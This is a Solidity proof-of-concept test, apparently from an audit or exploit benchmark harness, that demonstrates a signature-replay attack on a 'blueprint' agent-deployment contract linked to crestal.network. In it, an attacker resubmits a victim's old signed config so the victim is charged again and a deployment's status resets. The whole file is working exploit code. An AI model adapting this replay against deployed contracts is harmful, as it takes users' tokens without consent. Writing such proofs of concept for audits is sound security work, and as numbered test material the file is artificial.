// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_112_L14_r1 is ExhibitHarness {
    address internal alice;
    address internal bob;
    uint256 internal constant PK = 0xA11CE;
    uint256 internal constant COST = 100e18;
    string internal constant SERVER = "app.crestal.network";
    string internal constant OLD_CONFIG = "old-config";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(PK);
        bob = address(0xB0B);

        _setupPayment();
        _fundAlice();

        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        bytes32 reqId = _createAndProve();
        uint256 beforeBal = mockToken.balanceOf(alice);

        bytes memory sig = _signOldConfig(projectId);

        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), projectId, reqId, OLD_CONFIG, sig
        );

        assertEq(beforeBal - mockToken.balanceOf(alice), COST, "alice not charged on replay");

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof2");
        assertEq(blueprint.getDeploymentProof(reqId), "proof2", "status was not reset to Pickup");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function _createAndProve() private returns (bytes32 reqId) {
        vm.prank(alice);
        reqId = blueprint.createAgentWithToken(
            projectId, "proposal", address(0), "server", address(mockToken)
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);

        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof1");
    }

    function _signOldConfig(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, OLD_CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
